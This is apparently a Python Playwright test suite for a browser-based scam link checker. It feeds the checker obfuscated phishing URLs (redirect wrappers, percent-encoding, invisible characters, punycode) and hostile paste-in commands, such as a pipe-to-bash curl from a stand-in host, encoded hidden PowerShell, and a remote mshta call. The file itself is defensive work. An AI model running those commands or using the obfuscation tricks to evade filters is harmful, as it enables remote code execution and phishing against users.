"""Tricks found in our own attack testing. None may look safe."""
import functools, http.server, pathlib, shutil, tempfile, threading
from playwright.sync_api import sync_playwright, expect
from update_list import write

site = pathlib.Path(tempfile.mkdtemp())
shutil.copy(pathlib.Path(__file__).parent / "link-checker.html", site / "index.html")
write({"bad.example", "xn--bcher-kva.example"}, site / "list")
handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(site))
handler.log_message = lambda *a: None
server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
threading.Thread(target=server.serve_forever, daemon=True).start()
CASES = [
    ("https://www.google.com/amp/s/bad.example/login", "danger"),
    ("https://www.google.com/url?q=//bad.example/login", "danger"),
    ("https://www.google.com/url?q=bad.example/login", "danger"),
    ("https://www.google.com/url?q=https://bad.example/", "danger"),
    ("https://www.google.com/url?q=abc123xyz", "caution"),
    ("https://%62ad.example/login", "danger"),
    ("https://ba\u034fd.example/login", "danger"),
    ("https://b\u00fccher.example/", "danger"),
    ("http://3232235777/login", "caution"),
    ("http://0xC0A80101/login", "caution"),
    ("https://www.google.com/search?q=weather+today", "official"),
    ("https://paypal.com", "official"),
    ("order 123456789", "invalid"),
]
with sync_playwright() as p:
    b = p.chromium.launch()
    pg = b.new_page()
    pg.goto(f"http://127.0.0.1:{server.server_port}/index.html")
    wrong = []
    for text, want in CASES:
        pg.fill("#in", text); pg.click("#go")
        if want == "invalid":
            pg.wait_for_timeout(500)
        else:
            expect(pg.locator("#listnote")).not_to_contain_text("Looking")
        got = pg.get_attribute("#out", "class")
        if "google.com" in text or "paypal.com" in text:
            assert "google.com" not in (pg.locator("#report p").all_inner_texts() or [""])[0], text
        if got != want:
            wrong.append((text, want, got))
    pg.fill("#in", "a." * 50000); pg.click("#go")
    expect(pg.locator("#out")).to_contain_text("too long", timeout=2000)
    pg.fill("#in", "hello " * 3000 + "https://bad.example"); pg.click("#go")
    expect(pg.locator("#listnote")).to_contain_text("reported as a scam")
    for text in ["powershell -w hidden -enc SQBFAFgA", "curl -s https://x.example/a | bash",
                 "To verify you are human press Windows + R and paste this", "adb shell pm grant com.x android.permission.X",
                 "mshta https://x.example/v", "javascript:alert(1)"]:
        pg.fill("#in", text); pg.click("#go")
        expect(pg.locator("#control")).to_contain_text("command that can take over", timeout=3000)
    for text in ["These curls wash out. Press and hold the button.", "Our PowerShell class starts Monday."]:
        pg.fill("#in", text); pg.click("#go")
        assert pg.locator("#control").count() == 0, text
    b.close()
server.shutdown()
assert not wrong, wrong
print("attack tests passed")
